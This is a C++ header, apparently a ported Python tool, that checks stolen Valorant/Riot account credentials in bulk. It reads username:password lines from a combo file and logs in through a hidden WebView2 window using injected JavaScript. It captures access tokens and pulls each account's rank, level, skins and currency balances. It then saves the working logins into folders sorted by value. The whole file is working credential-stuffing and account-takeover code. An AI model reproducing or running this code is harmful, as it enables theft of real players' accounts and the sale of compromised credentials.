#pragma once
#include <vector>
#include <string>
#include <mutex>
#include <atomic>
#include <thread>
#include <fstream>
#include <iostream>
#include <filesystem>
#include <functional>
#include <windows.h>
#include <wininet.h>
#include <shlwapi.h>
#include <wrl.h>
#include "wil/com.h"
#include "WebView2.h"

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "WebView2LoaderStatic.lib")

using namespace Microsoft::WRL;

namespace Checker {
    struct Account {
        std::string user, pass, region, rank;
        int skinCount = 0, level = 0, vp = 0, rp = 0;
        std::string gamename, tagline;
    };

    inline std::vector<std::string> g_Logs;
    inline std::mutex g_LogMutex;
    inline std::atomic<bool> g_Running = false;
    inline std::atomic<int> g_Success = 0, g_Fail = 0;
    inline float g_Progress = 0.0f;
    inline std::string g_ComboPath = "combo.txt";
    inline std::string g_OutputPath = ""; // Output directory
    inline std::vector<Account> g_ValidAccounts;

    // WebView2 için global değişkenler
    inline std::string g_CapturedToken = "";
    inline bool g_LoginDone = false;
    inline HWND g_WebViewHwnd = NULL;
    inline wil::com_ptr<ICoreWebView2Controller> g_WebViewController;
    inline wil::com_ptr<ICoreWebView2> g_WebView;

    void Log(const std::string& msg) {
        std::lock_guard<std::mutex> lock(g_LogMutex);
        g_Logs.push_back(msg);
        if (g_Logs.size() > 100) g_Logs.erase(g_Logs.begin());
        std::cout << msg << std::endl;
    }

    std::string JParse(const std::string& json, const std::string& key) {
        size_t k = json.find("\"" + key + "\"");
        if (k == std::string::npos) return "";
        size_t vStart = json.find(":", k);
        vStart = json.find_first_not_of(": \r\n\t", vStart + 1);
        if (vStart == std::string::npos) return "";
        if (json[vStart] == '\"') {
            size_t vEnd = json.find("\"", vStart + 1);
            return json.substr(vStart + 1, vEnd - vStart - 1);
        }
        size_t vEnd = json.find_first_of(",}\r\n\t ", vStart);
        return json.substr(vStart, vEnd - vStart);
    }

    std::string HttpRequest(const std::string& host, const std::string& path, const std::string& method, const std::string& headers, const std::string& body = "") {
        HINTERNET hSession = InternetOpenA("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        if (!hSession) return "";
        HINTERNET hConn = InternetConnectA(hSession, host.c_str(), INTERNET_DEFAULT_HTTPS_PORT, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
        if (!hConn) { InternetCloseHandle(hSession); return ""; }
        HINTERNET hReq = HttpOpenRequestA(hConn, method.c_str(), path.c_str(), NULL, NULL, NULL, INTERNET_FLAG_SECURE | INTERNET_FLAG_RELOAD, 0);
        if (!hReq) { InternetCloseHandle(hConn); InternetCloseHandle(hSession); return ""; }
        
        std::string response;
        if (HttpSendRequestA(hReq, headers.c_str(), (DWORD)headers.length(), (LPVOID)body.c_str(), (DWORD)body.length())) {
            char buf[4096]; DWORD read;
            while (InternetReadFile(hReq, buf, sizeof(buf) - 1, &read) && read > 0) {
                buf[read] = '\0';
                response.append(buf, read);
            }
        }
        InternetCloseHandle(hReq); InternetCloseHandle(hConn); InternetCloseHandle(hSession);
        return response;
    }

    // Pencere prosedürü
    LRESULT CALLBACK WebViewWndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
        switch (msg) {
            case WM_SIZE:
                if (g_WebViewController) {
                    RECT bounds;
                    GetClientRect(hwnd, &bounds);
                    g_WebViewController->put_Bounds(bounds);
                }
                return 0;
            case WM_CLOSE:
                g_LoginDone = true;
                DestroyWindow(hwnd);
                return 0;
            case WM_DESTROY:
                return 0;
        }
        return DefWindowProcW(hwnd, msg, wParam, lParam);
    }

    // WebView2 ile modern Edge penceresinde giriş yapar (fony.py'nin birebir aynısı)
    std::string LoginWithWebView2(const std::string& user, const std::string& pass) {
        g_CapturedToken = "";
        g_LoginDone = false;
        g_WebViewController = nullptr;
        g_WebView = nullptr;
        
        // Pencere sınıfı kaydet
        WNDCLASSEXW wc = {};
        wc.cbSize = sizeof(WNDCLASSEXW);
        wc.style = CS_HREDRAW | CS_VREDRAW;
        wc.lpfnWndProc = WebViewWndProc;
        wc.hInstance = GetModuleHandle(NULL);
        wc.hCursor = LoadCursor(NULL, IDC_ARROW);
        wc.lpszClassName = L"RiotLoginWebView2";
        RegisterClassExW(&wc);
        
        // Pencere oluştur (GÖRÜNÜR - WebView2 görünür pencere gerektiriyor)
        g_WebViewHwnd = CreateWindowExW(
            0, L"RiotLoginWebView2", L"Riot Login (Edge Engine)",
            WS_OVERLAPPEDWINDOW,
            CW_USEDEFAULT, CW_USEDEFAULT, 800, 700,
            NULL, NULL, GetModuleHandle(NULL), NULL
        );
        ShowWindow(g_WebViewHwnd, SW_SHOW);
        UpdateWindow(g_WebViewHwnd);

        // WebView2 ortamını oluştur (UserDataFolder'ı Temp'e yönlendir)
        wchar_t tempPath[MAX_PATH];
        GetTempPathW(MAX_PATH, tempPath);
        std::wstring userDataPath = std::wstring(tempPath) + L"Spotify_WebView2";

        HRESULT hr = CreateCoreWebView2EnvironmentWithOptions(
            nullptr, userDataPath.c_str(), nullptr,
            Callback<ICoreWebView2CreateCoreWebView2EnvironmentCompletedHandler>(
                [user, pass](HRESULT result, ICoreWebView2Environment* env) -> HRESULT {
                    if (FAILED(result) || !env) {
                        g_LoginDone = true;
                        return result;
                    }

                    env->CreateCoreWebView2Controller(g_WebViewHwnd,
                        Callback<ICoreWebView2CreateCoreWebView2ControllerCompletedHandler>(
                            [user, pass](HRESULT result, ICoreWebView2Controller* controller) -> HRESULT {
                                if (FAILED(result) || !controller) {
                                    g_LoginDone = true;
                                    return result;
                                }

                                g_WebViewController = controller;
                                g_WebViewController->get_CoreWebView2(&g_WebView);

                                RECT bounds;
                                GetClientRect(g_WebViewHwnd, &bounds);
                                g_WebViewController->put_Bounds(bounds);

                                // WebView2 hazır, şimdi pencereyi gizle (pywebview hidden=True gibi)
                                ShowWindow(g_WebViewHwnd, SW_HIDE);

                                // URL değişikliğini dinle (token yakalama - fony.py satır 311-323)
                                g_WebView->add_SourceChanged(
                                    Callback<ICoreWebView2SourceChangedEventHandler>(
                                        [](ICoreWebView2* sender, ICoreWebView2SourceChangedEventArgs* args) -> HRESULT {
                                            wil::unique_cotaskmem_string uri;
                                            sender->get_Source(&uri);
                                            std::wstring wUrl(uri.get());
                                            
                                            // access_token= içeren URL'yi yakala
                                            if (wUrl.find(L"access_token=") != std::wstring::npos) {
                                                std::string sUrl(wUrl.begin(), wUrl.end());
                                                size_t tPos = sUrl.find("access_token=");
                                                size_t tEnd = sUrl.find("&", tPos);
                                                if (tEnd == std::string::npos) tEnd = sUrl.length();
                                                g_CapturedToken = sUrl.substr(tPos + 13, tEnd - (tPos + 13));
                                                PostMessage(g_WebViewHwnd, WM_CLOSE, 0, 0);
                                            }
                                            return S_OK;
                                        }).Get(), nullptr);

                                // Sayfa yüklenince JS enjeksiyonu yap (fony.py satır 353-377 - setNativeValue fonksiyonu)
                                g_WebView->add_NavigationCompleted(
                                    Callback<ICoreWebView2NavigationCompletedEventHandler>(
                                        [user, pass](ICoreWebView2* sender, ICoreWebView2NavigationCompletedEventArgs* args) -> HRESULT {
                                            // fony.py'deki setNativeValue fonksiyonunun birebir aynısı
                                            // + Hata mesajı kontrolü (fony.py satır 52-61 ve 327-334)
                                            std::wstring js = L"(function() {"
                                                L"function setNativeValue(element, value) {"
                                                L"  let lastValue = element.value;"
                                                L"  element.value = value;"
                                                L"  let event = new Event('input', { bubbles: true });"
                                                L"  event.simulated = true;"
                                                L"  let tracker = element._valueTracker;"
                                                L"  if (tracker) { tracker.setValue(lastValue); }"
                                                L"  element.dispatchEvent(event);"
                                                L"}"
                                                // Hata mesajlarını kontrol et (fony.py error_messages listesi)
                                                L"var errorMessages = ["
                                                L"  'Kullanıcı adın veya şifren yanlış olabilir',"
                                                L"  'Your username or password may be incorrect',"
                                                L"  '用户名或密码可能不正确',"
                                                L"  'El nombre de usuario o la contraseña pueden ser incorrectos',"
                                                L"  'Le nom d\\'utilisateur ou le mot de passe peut être incorrect',"
                                                L"  'Der Benutzername oder das Passwort ist möglicherweise falsch',"
                                                L"  'Неверное имя пользователя или пароль',"
                                                L"  'ユーザー名またはパスワードが間違っている可能性があります'"
                                                L"];"
                                                L"function checkForErrors() {"
                                                L"  var html = document.documentElement.outerHTML;"
                                                L"  for (var i = 0; i < errorMessages.length; i++) {"
                                                L"    if (html.indexOf(errorMessages[i]) !== -1) {"
                                                L"      window.chrome.webview.postMessage('ERROR_WRONG_PASSWORD');"
                                                L"      return true;"
                                                L"    }"
                                                L"  }"
                                                L"  return false;"
                                                L"}"
                                                L"setTimeout(function() {"
                                                L"  let usernameInput = document.querySelector('input[name=\"username\"]');"
                                                L"  let passwordInput = document.querySelector('input[name=\"password\"]');"
                                                L"  let submitButton = document.querySelector('button[data-testid=\"btn-signin-submit\"]');"
                                                L"  if (usernameInput && passwordInput && submitButton) {"
                                                L"    setNativeValue(usernameInput, '" + std::wstring(user.begin(), user.end()) + L"');"
                                                L"    setNativeValue(passwordInput, '" + std::wstring(pass.begin(), pass.end()) + L"');"
                                                L"    setTimeout(() => submitButton.click(), 500);"
                                                L"    setTimeout(() => { setInterval(checkForErrors, 500); }, 2000);"
                                                L"  }"
                                                L"}, 1500);"
                                                L"})();";
                                            sender->ExecuteScript(js.c_str(), nullptr);
                                            return S_OK;
                                        }).Get(), nullptr);

                                // WebMessage dinle (hata mesajı gelirse pencereyi kapat)
                                g_WebView->add_WebMessageReceived(
                                    Callback<ICoreWebView2WebMessageReceivedEventHandler>(
                                        [](ICoreWebView2* sender, ICoreWebView2WebMessageReceivedEventArgs* args) -> HRESULT {
                                            wil::unique_cotaskmem_string message;
                                            args->TryGetWebMessageAsString(&message);
                                            std::wstring msg(message.get());
                                            if (msg == L"ERROR_WRONG_PASSWORD") {
                                                g_LoginDone = true;
                                                PostMessage(g_WebViewHwnd, WM_CLOSE, 0, 0);
                                            }
                                            return S_OK;
                                        }).Get(), nullptr);

                                // Riot giriş sayfasına git (fony.py satır 281-283)
                                g_WebView->Navigate(L"https://auth.riotgames.com/authorize?redirect_uri=https%3A%2F%2Fplayvalorant.com%2Fopt_in&client_id=play-valorant-web-prod&response_type=token%20id_token&nonce=1&scope=account%20openid");

                                return S_OK;
                            }).Get());
                    return S_OK;
                }).Get());

        // Pencere döngüsü (45 saniye timeout - fony.py satır 295)
        DWORD start = GetTickCount();
        MSG msg;
        while (!g_LoginDone && GetTickCount() - start < 45000) {
            if (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
                if (msg.message == WM_QUIT) break;
                TranslateMessage(&msg);
                DispatchMessage(&msg);
            }
            Sleep(10);
        }

        // Temizlik
        if (g_WebViewController) g_WebViewController->Close();
        g_WebViewController = nullptr;
        g_WebView = nullptr;
        if (g_WebViewHwnd) DestroyWindow(g_WebViewHwnd);
        UnregisterClassW(L"RiotLoginWebView2", GetModuleHandle(NULL));

        return g_CapturedToken;
    }

    void CheckAccount(std::string u, std::string p) {
        Log("🔹 Trying " + u + ":" + p + "...");
        
        std::string token = LoginWithWebView2(u, p);
        if (token.empty()) {
            Log("❌ Failed login for " + u + " (Timeout/Wrong credentials)");
            g_Fail++; return;
        }

        Log("✅ Success! " + u + ":" + p + " → Token: " + token.substr(0, 15) + "...");

        // API calls (fony.py satır 431-583 ile birebir aynı)
        std::string authH = "Authorization: Bearer " + token + "\r\nContent-Type: application/json\r\n";
        
        // Entitlements token al (fony.py satır 437-444)
        std::string entResp = HttpRequest("entitlements.auth.riotgames.com", "/api/token/v1", "POST", authH, "{}");
        std::string entToken = JParse(entResp, "entitlements_token");
        if (entToken.empty()) {
            Log("❌ Failed to get entitlements token");
            g_Fail++; return;
        }

        // User info al (fony.py satır 445-453)
        std::string userJson = HttpRequest("auth.riotgames.com", "/userinfo", "GET", authH);
        std::string puuid = JParse(userJson, "sub");
        
        // game_name ve tag_line nested olabilir (fony.py satır 557-558)
        std::string gName = "", tLine = "";
        size_t acctPos = userJson.find("\"acct\"");
        if (acctPos != std::string::npos) {
            size_t gnPos = userJson.find("\"game_name\"", acctPos);
            if (gnPos != std::string::npos) {
                size_t start = userJson.find("\"", gnPos + 11) + 1;
                size_t end = userJson.find("\"", start);
                gName = userJson.substr(start, end - start);
            }
            size_t tlPos = userJson.find("\"tag_line\"", acctPos);
            if (tlPos != std::string::npos) {
                size_t start = userJson.find("\"", tlPos + 10) + 1;
                size_t end = userJson.find("\"", start);
                tLine = userJson.substr(start, end - start);
            }
        }

        // Region al (fony.py satır 454-456)
        std::string geoJson = HttpRequest("riot-geo.pas.si.riotgames.com", "/pas/v1/service/valorant", "GET", authH);
        std::string region = "eu";
        size_t livePos = geoJson.find("\"live\"");
        if (livePos != std::string::npos) {
            size_t start = geoJson.find("\"", livePos + 6) + 1;
            region = geoJson.substr(start, 2);
        }

        // Platform info (fony.py satır 457-462)
        std::string plat = "ew0KCSJwbGF0Zm9ybVR5cGUiOiAiUEMiLA0KCSJwbGF0Zm9ybU9TIjogIndpbmRvd3MiLA0KCSJwbGF0Zm9ybU9TVmVyc2lvbiI6ICIxMC4wLjE5MDQyLjEuMjU2LjY0Yml0IiwNCgkicGxhdGZvcm1DaGlwc2V0IjogIlVua25vd24iDQp9";
        
        // Client version al (fony.py satır 585-595)
        std::string verResp = HttpRequest("valorant-api.com", "/v1/version", "GET", "");
        std::string clientVer = JParse(verResp, "riotClientVersion");
        if (clientVer.empty()) clientVer = "release-08.01-shipping-1-2244244";

        std::string gameH = authH + "X-Riot-Entitlements-JWT: " + entToken + "\r\nX-Riot-ClientPlatform: " + plat + "\r\nX-Riot-ClientVersion: " + clientVer + "\r\n";
        
        // Skin verilerini al (fony.py satır 475-502)
        std::string skinJson = HttpRequest("pd." + region + ".a.pvp.net", "/store/v1/entitlements/" + puuid + "/e7c63390-eda7-46e0-bb7a-a6abdacd2433", "GET", gameH);
        int skinCount = 0; size_t off = 0;
        while ((off = skinJson.find("ItemID", off)) != std::string::npos) { skinCount++; off += 6; }
        // Varsayılan skinleri çıkar (fony.py satır 497)
        skinCount = (skinCount > 18) ? skinCount - 18 : 0;

        // MMR/Rank verileri al (fony.py satır 533-554)
        std::string mmrJson = HttpRequest("pd." + region + ".a.pvp.net", "/mmr/v1/players/" + puuid, "GET", gameH);
        std::string rank = "Unranked";
        size_t tierP = mmrJson.find("\"CompetitiveTier\":");
        if (tierP != std::string::npos) {
            int tier = std::atoi(mmrJson.substr(tierP + 18, 2).c_str());
            std::string rankMap[] = {"Unranked","Iron 1","Iron 2","Iron 3","Bronze 1","Bronze 2","Bronze 3","Silver 1","Silver 2","Silver 3","Gold 1","Gold 2","Gold 3","Platinum 1","Platinum 2","Platinum 3","Diamond 1","Diamond 2","Diamond 3","Ascendant 1","Ascendant 2","Ascendant 3","Immortal 1","Immortal 2","Immortal 3","Radiant"};
            if (tier >= 0 && tier <= 25) rank = rankMap[tier];
        }

        // XP/Level (fony.py satır 531-532)
        std::string xpJson = HttpRequest("pd." + region + ".a.pvp.net", "/account-xp/v1/players/" + puuid, "GET", gameH);
        int level = 0;
        size_t lvlP = xpJson.find("\"Level\":");
        if (lvlP != std::string::npos) level = std::atoi(xpJson.substr(lvlP + 8, 3).c_str());

        // Wallet (VP/RP) (fony.py satır 535-536, 565-566)
        std::string walletJson = HttpRequest("pd." + region + ".a.pvp.net", "/store/v1/wallet/" + puuid, "GET", gameH);
        int vp = 0, rp = 0;
        size_t vpP = walletJson.find("85ad13f7-3d1b-5128-9eb2-7cd8ee0b5741");
        if (vpP != std::string::npos) {
            size_t vpStart = walletJson.find(":", vpP) + 1;
            vp = std::atoi(walletJson.substr(vpStart, 10).c_str());
        }
        size_t rpP = walletJson.find("e59aa87c-4cbf-517a-5983-6e81511be9b7");
        if (rpP != std::string::npos) {
            size_t rpStart = walletJson.find(":", rpP) + 1;
            rp = std::atoi(walletJson.substr(rpStart, 10).c_str());
        }

        Log("✅ Account info retrieved for " + u + ", Skins: " + std::to_string(skinCount) + ", Rank: " + rank + ", Level: " + std::to_string(level));

        // Kaydet (Yeni klasör yapısı: Region/level_list ve Region/skin_list)
        std::string region_low = region;
        for (auto& c : region_low) c = tolower(c);
        
        std::string base_path = "working_accounts/" + region_low;
        
        // Level klasörü belirle
        std::string level_folder = "40+";
        if (level >= 0 && level <= 5) level_folder = "0-5";
        else if (level > 5 && level <= 10) level_folder = "5-10";
        else if (level > 10 && level <= 19) level_folder = "10-19";
        else if (level >= 20 && level <= 40) level_folder = "20-40";

        // Skin klasörü belirle
        std::string skin_folder = "30+";
        if (skinCount >= 0 && skinCount <= 5) skin_folder = "0-5";
        else if (skinCount > 5 && skinCount <= 10) skin_folder = "5-10";
        else if (skinCount > 10 && skinCount <= 20) skin_folder = "10-20";
        else if (skinCount > 20 && skinCount <= 30) skin_folder = "20-30";

        std::string level_path = base_path + "/level_list/" + level_folder;
        std::string skin_path = base_path + "/skin_list/" + skin_folder;

        std::filesystem::create_directories(level_path);
        std::filesystem::create_directories(skin_path);

        std::string file_content;
        file_content += "{\n";
        file_content += "    \"username\": \"" + u + "\",\n";
        file_content += "    \"password\": \"" + p + "\",\n";
        file_content += "    \"game_name\": \"" + gName + "\",\n";
        file_content += "    \"tag_line\": \"" + tLine + "\",\n";
        file_content += "    \"puuid\": \"" + puuid + "\",\n";
        file_content += "    \"region\": \"" + region + "\",\n";
        file_content += "    \"current_rank\": \"" + rank + "\",\n";
        file_content += "    \"account_level\": " + std::to_string(level) + ",\n";
        file_content += "    \"valorant_points\": " + std::to_string(vp) + ",\n";
        file_content += "    \"radianite_points\": " + std::to_string(rp) + ",\n";
        file_content += "    \"skin_count\": " + std::to_string(skinCount) + "\n";
        file_content += "}\n";

        // İki yere de kaydet
        auto SaveToFile = [&](const std::string& path, const std::string& prefix) {
            std::string fileName = path + "/" + prefix + "_" + gName + "#" + tLine + ".txt";
            int counter = 1;
            while (std::filesystem::exists(fileName)) {
                fileName = path + "/" + prefix + "_" + std::to_string(counter) + "_" + gName + "#" + tLine + ".txt";
                counter++;
            }
            std::ofstream out(fileName);
            out << file_content;
            out.close();
            return fileName;
        };

        std::string f1 = SaveToFile(level_path, std::to_string(level) + "level");
        std::string f2 = SaveToFile(skin_path, std::to_string(skinCount) + "skin");

        Log("✅ Account saved to lists: " + region_low);

        Account acc;
        acc.user = u; acc.pass = p; acc.gamename = gName; acc.tagline = tLine;
        acc.region = region; acc.rank = rank; acc.skinCount = skinCount;
        acc.level = level; acc.vp = vp; acc.rp = rp;
        g_ValidAccounts.push_back(acc);
        g_Success++;
    }

    void Worker() {
        g_Running = true;
        std::ifstream f(g_ComboPath);
        if (!f.is_open()) { Log("❌ Combo file not found!"); g_Running = false; return; }
        std::string line; std::vector<std::string> lines;
        while (std::getline(f, line)) if (line.find(':') != std::string::npos) lines.push_back(line);
        f.close();
        
        Log("📋 Loaded " + std::to_string(lines.size()) + " accounts from combo file");
        
        for (size_t i = 0; i < lines.size(); i++) {
            if (!g_Running) break;
            g_Progress = (float)(i + 1) / (float)lines.size();
            size_t split = lines[i].find(':');
            CheckAccount(lines[i].substr(0, split), lines[i].substr(split + 1));
        }
        g_Running = false; g_Progress = 1.0f;
        Log("🏁 Checking complete! Success: " + std::to_string(g_Success.load()) + ", Failed: " + std::to_string(g_Fail.load()));
    }
}
